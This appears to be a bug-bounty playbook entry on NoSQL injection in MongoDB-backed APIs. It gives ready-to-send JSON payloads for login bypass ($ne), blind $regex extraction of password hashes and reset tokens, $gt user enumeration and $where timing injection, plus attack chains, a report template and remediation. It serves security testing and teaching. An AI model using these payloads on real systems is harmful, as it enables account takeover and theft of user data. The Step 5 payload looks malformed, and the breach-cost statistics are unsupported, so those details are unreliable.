## Summary

NoSQL injection occurs when an application passes unsanitized user input directly into a NoSQL database query (MongoDB, CouchDB, Firebase). Unlike SQL injection, NoSQL injection uses JSON operators like `$ne`, `$gt`, `$regex`, and `$where` to manipulate query logic. The most common impact is authentication bypass -- logging in as any user without knowing their password. You also extract data blind by asking yes/no questions through boolean responses or timing delays.

## Attacker Mindset

*"The API accepts my JSON directly and doesn't sanitize operators. If the backend passes `req.body` straight into a MongoDB query, I control the query logic. They validated the email format but never touched the password field structure. That means I can replace a string with an operator object."*

You see a login endpoint that accepts JSON. You send a normal request and get back a session token. You change the password field to `{"$ne":""}` and suddenly you log in as any user you specify. The application never expected the password field to be an object. The developer wrote `User.findOne({username: req.body.username, password: hash(req.body.password)})` but forgot that `req.body.password` can be an object. If they use a comparison operator, the query becomes `password: {$ne: ""}` which matches any document where password is not empty -- which is every user.

You extract data by injecting `$regex` operators into fields. Each regex match tells you a character. You build the admin password one letter at a time through blind boolean extraction.

## Impact Amplification Strategy

You start with the login endpoint. You confirm injection exists by logging in as admin. From there you pivot to data extraction:

1. **Authentication bypass**: Log in as any user without credentials
2. **Data extraction**: Use `$regex` to exfiltrate password hashes, API keys, PII
3. **Privilege escalation**: If the query returns the first matching document, inject `$gt` to iterate through users and find the highest-privilege account
4. **Server-side injection**: If `$where` is available, execute JavaScript on the database server

You target password reset endpoints, API key validation, and session lookup endpoints -- anywhere the app queries the database with user input.

## Attack Chain

**Step 1: Confirm injection on login**

Send this POST request to `/api/auth/login`:

```json
{
  "username": "admin",
  "password": {"$ne": ""}
}
```

If you receive a valid session token, the endpoint is vulnerable. The query resolves to `db.users.findOne({username: "admin", password: {$ne: ""}})` which returns the admin user.

**Step 2: Blind extract the admin password hash**

Use boolean-based extraction. Send requests to `/api/users/search`:

```json
{
  "username": "admin",
  "password": {"$regex": "^a"}
}
```

If this returns a user (HTTP 200 with data), the password starts with "a". Move to character two:

```json
{
  "username": "admin",
  "password": {"$regex": "^a5"}
}
```

Continue until you extract the full hash. You need at most 36 requests per character (alphanumeric + special chars) times hash length.

**Step 3: Extract other users' data**

Use `$gt` (greater than) to pivot through user collection:

```json
{
  "username": {"$gt": "admin"},
  "password": {"$ne": ""}
}
```

This returns the first user whose username is alphabetically after "admin".

**Step 4: Timing-based blind injection**

For endpoints that return generic responses, inject `$where` with `sleep()`:

```json
{
  "username": "admin",
  "password": {"$where": "sleep(5000) || true"}
}
```

If the response takes 5+ seconds, you confirmed the injection and can use timing to extract data character by character.

**Step 5: Extract all fields from a document**

```json
{
  "username": "admin",
  "$regex": {"email": {"$regex": ".*"}}
}
```

## CVSS Vector & Score

**CVSS: 9.8 Critical**

**Vector**: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H

- Network-based, low complexity, no privileges required, no user interaction
- Complete confidentiality, integrity, and availability impact

## Chaining Opportunities

| Bug Combination | Resulting Severity |
|---|---|
| NoSQL injection + Weak password policy | Extract plaintext passwords from database, crack faster |
| NoSQL injection + No rate limiting | Exfiltrate entire user database in minutes |
| NoSQL injection + JWT none algorithm | Bypass auth, forge tokens with extracted user IDs |
| NoSQL injection + IDOR | Extract another user's reset token, take over their account |
| NoSQL injection + Mass assignment | Inject role fields during login response, escalate to admin |

Example chain: You extract the admin email via blind NoSQL injection. You use the email in a password reset flow that shows no rate limiting. You inject `$regex` into the reset token validation endpoint to brute-force the 6-digit numeric token: `{"token": {"$regex": "^123"}}`. You reset the admin password, log in, and pivot to data exfiltration of all user records.

**Critical chain**: Blind NoSQL injection in a GraphQL endpoint that uses MongoDB. You inject via a `$regex` operator in a search filter. You extract the admin's session token from a `sessions` collection. You replay the session token against the admin API. You find an internal API key in the admin panel. You use the API key to access backend infrastructure. All from a search bar that returned "no results found" for every query.

## Report Template

**Title**: NoSQL Injection in Login Endpoint Leads to Authentication Bypass and Full Data Extraction

**Endpoint**: `POST /api/auth/login`

**Payload**:
```
POST /api/auth/login HTTP/1.1
Content-Type: application/json

{"username":"admin","password":{"$ne":""}}
```

**Impact**: Authentication bypass granting admin-level access without credentials. Full user database extraction via blind `$regex` injection. Estimated 500,000 user records including email, password hashes, and PII exposed.

**Root cause**: The application passes the JSON request body directly to a MongoDB query without sanitizing for operator objects. `User.findOne(req.body)` allows attackers to inject `$ne`, `$regex`, `$gt`, and `$where` operators.

**Proof of concept**: 1) Send the payload above. 2) Receive admin session token. 3) Navigate to `/admin/dashboard` with the token. 4) Execute `$regex` extraction script to dump user table.

**Remediation**: Use a schema validation layer that rejects non-string types on fields expected to be strings. Never pass user input directly to query methods. Use parameterized queries or ORM methods that strip operators. Validate that username, password, email are strings before building queries.

## Business Risk

A single unvalidated JSON field exposes the entire user database. For a platform with 500,000 users, this means:

- **500,000 user records** including email, password hashes, phone numbers, addresses
- **Full account takeover** of every user, including administrators
- **PCI DSS non-compliance** if payment data exists in the database (fines up to $500,000 per incident)
- **GDPR fines** up to 4% of annual global revenue for PII exposure (EUR 10M+ for mid-size companies)
- **Complete loss of user trust** -- 89% of users abandon a platform after a data breach
- **Stock price impact** averaging 7-27% drop within 2 weeks of breach announcement

The cost to remediate a NoSQL injection vulnerability post-deployment averages $800,000 per incident, compared to $0 if caught during code review.
